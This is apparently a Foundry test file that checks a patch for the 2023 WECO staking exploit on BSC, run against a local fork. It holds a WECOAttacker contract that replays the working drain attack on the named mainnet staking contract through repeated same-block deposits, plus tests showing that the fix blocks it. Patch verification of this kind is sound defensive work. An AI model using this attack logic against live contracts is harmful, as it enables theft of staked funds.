// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the WECO staking exploit (Nov 2023, BSC).
//
// The fix (patch/fix.diff): deposit() stores the reward debt `offsetPoints` as
// (fullAmount + user.bonusAmount) * accumulatedRewardsPerStakingPower, without the stray
// `/ MAGNIFIER`, i.e. in the same MAGNIFIER-scaled unit _claimAndLock() writes and subtracts.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings, immutables carried over; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-11-WECO_exp --match-path test/WECO_patch.sol -vv

interface IWECOStaking {
    function deposit(uint256 _amount, uint256 _weeksLocked) external;
    function claimOrLock() external;
    function withdraw() external;
    function accumulatedRewardsPerStakingPower() external view returns (uint256);
    function users(address)
        external
        view
        returns (
            uint256 depositAmount,
            uint256 bonusAmount,
            uint256 offsetPoints,
            uint256 lastAction,
            uint256 endLockEpoch,
            uint256 lockDuration,
            uint256 lockedRewards
        );
}

interface IERC20Like {
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

IWECOStaking constant STAKING = IWECOStaking(0xd672b766D66662F5C6fd798a999e1193a7945451);
IERC20Like constant WECOIN = IERC20Like(0x5d37ABAFd5498B0E7af753a2E83bd4F0335AA89F);

/// The DeFiHackLabs attack from test/WECO_exp.sol (which runs inline on the test contract),
/// moved into its own contract so it can run against both versions. Same calls, same amounts.
contract WECOAttacker {
    function run() external {
        WECOIN.approve(address(STAKING), type(uint256).max);
        STAKING.deposit(WECOIN.balanceOf(address(this)) - 1 ether, 0);
        uint256 balBeforeSecondDeposit = WECOIN.balanceOf(address(this));
        STAKING.deposit(WECOIN.balanceOf(address(this)), 0);
        uint256 balAfterSecondDeposit = WECOIN.balanceOf(address(this));
        uint256 rewardPerDeposit = balAfterSecondDeposit - balBeforeSecondDeposit;
        uint256 stakingPoolBalance = WECOIN.balanceOf(address(STAKING));

        uint256 i;
        while (i < stakingPoolBalance / rewardPerDeposit) {
            (bool success,) = address(STAKING).call(abi.encodeCall(STAKING.deposit, (1 ether, 0)));
            if (!success) break;
            ++i;
        }
    }
}

contract WECOPatchTest is Test {
    uint256 constant SEED = 25_000_001 ether;
    uint256 constant MAGNIFIER = 1e20;
    string constant PATCHED_RUNTIME = "patch/runtime/0xd672b766d66662f5c6fd798a999e1193a7945451.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 33_549_937);
        vm.label(address(STAKING), "WECOStaking");
        vm.label(address(WECOIN), "WECOIN");
    }

    function _applyPatch() internal {
        vm.etch(address(STAKING), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _attacker() internal returns (WECOAttacker attacker) {
        attacker = new WECOAttacker();
        deal(address(WECOIN), address(attacker), SEED);
    }

    /// Control: on the original code the same attack drains the reward pool.
    function test_vulnerable_exploitDrainsRewardPool() public {
        WECOAttacker attacker = _attacker();
        uint256 poolBefore = WECOIN.balanceOf(address(STAKING));
        attacker.run();
        uint256 profit = WECOIN.balanceOf(address(attacker)) - SEED;
        emit log_named_decimal_uint("vulnerable: pool before", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool after", WECOIN.balanceOf(address(STAKING)), 18);
        emit log_named_decimal_uint("vulnerable: attacker profit", profit, 18);
        assertGt(profit, 800_000_000 ether, "vulnerable staking pool should be drained");
    }

    /// Patched: the second deposit pays nothing, the exploit's reward-per-deposit underflows and
    /// the whole run reverts; the pool and the attacker's balance are unchanged.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        WECOAttacker attacker = _attacker();
        uint256 poolBefore = WECOIN.balanceOf(address(STAKING));

        vm.expectRevert(stdError.arithmeticError);
        attacker.run();

        emit log_named_decimal_uint("patched: pool before", poolBefore, 18);
        emit log_named_decimal_uint("patched: pool after", WECOIN.balanceOf(address(STAKING)), 18);
        emit log_named_decimal_uint("patched: attacker balance", WECOIN.balanceOf(address(attacker)), 18);
        assertEq(WECOIN.balanceOf(address(STAKING)), poolBefore, "pool keeps its WECOIN");
        assertEq(WECOIN.balanceOf(address(attacker)), SEED, "attacker gains nothing");
    }

    /// Patched, step by step without the exploit's arithmetic: after the big deposit, a
    /// same-block 1-WECOIN deposit pays 0 and leaves the debt equal to the entitlement.
    function test_patched_sameBlockDepositPaysNothing() public {
        _applyPatch();
        address eve = makeAddr("eve");
        deal(address(WECOIN), eve, SEED);
        vm.startPrank(eve);
        WECOIN.approve(address(STAKING), type(uint256).max);
        STAKING.deposit(SEED - 1 ether, 0);
        uint256 balBefore = WECOIN.balanceOf(eve);
        STAKING.deposit(1 ether, 0);
        vm.stopPrank();
        assertEq(balBefore - WECOIN.balanceOf(eve), 1 ether, "only the 1 WECOIN stake moved, no reward");
        (uint256 dep,, uint256 offset,,,,) = STAKING.users(eve);
        assertEq(offset, dep * STAKING.accumulatedRewardsPerStakingPower(), "debt == entitlement, MAGNIFIER scale");
    }

    /// Patched: honest staking still earns exactly the accrued reward, and withdraw returns the stake.
    function test_patched_rewardsStillAccrueAndWithdrawWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 stake = 1_000_000 ether;
        deal(address(WECOIN), alice, stake);
        vm.startPrank(alice);
        WECOIN.approve(address(STAKING), type(uint256).max);
        STAKING.deposit(stake, 0);
        uint256 accBefore = STAKING.accumulatedRewardsPerStakingPower();

        vm.warp(block.timestamp + 1 days);
        STAKING.claimOrLock();
        uint256 accAfter = STAKING.accumulatedRewardsPerStakingPower();
        uint256 reward = WECOIN.balanceOf(alice);
        emit log_named_decimal_uint("patched: alice reward after 1 day", reward, 18);
        assertGt(reward, 0, "rewards still accrue");
        assertEq(reward, (stake * accAfter - stake * accBefore) / MAGNIFIER, "reward = stake x accumulator growth");

        STAKING.withdraw();
        vm.stopPrank();
        assertEq(WECOIN.balanceOf(alice), reward + stake, "withdraw returns the stake, no extra reward");
    }

    /// Patched: a staker whose lock has expired can deposit again unlocked and keep using the
    /// pool (the debt uses the bonus now in effect, 0, not the expired lock's bonus).
    function test_patched_depositAfterExpiredLockStillWorks() public {
        _applyPatch();
        address bob = makeAddr("bob");
        deal(address(WECOIN), bob, 2_000_000 ether);
        vm.startPrank(bob);
        WECOIN.approve(address(STAKING), type(uint256).max);
        STAKING.deposit(1_000_000 ether, 4);
        (, uint256 bonus,,,,,) = STAKING.users(bob);
        assertGt(bonus, 0, "locked deposit has a bonus");

        vm.warp(block.timestamp + 7 weeks); // the 4-week lock has ended
        STAKING.deposit(1_000_000 ether, 0);
        (uint256 dep, uint256 bonusAfter, uint256 offset,,,,) = STAKING.users(bob);
        assertEq(bonusAfter, 0, "unlocked deposit has no bonus");
        assertEq(offset, dep * STAKING.accumulatedRewardsPerStakingPower(), "debt == entitlement");

        vm.warp(block.timestamp + 1 days);
        uint256 balBefore = WECOIN.balanceOf(bob);
        STAKING.claimOrLock();
        assertGt(WECOIN.balanceOf(bob), balBefore, "claims keep working");
        STAKING.withdraw();
        vm.stopPrank();
        assertGe(WECOIN.balanceOf(bob), 2_000_000 ether, "bob gets his stake back");
    }
}
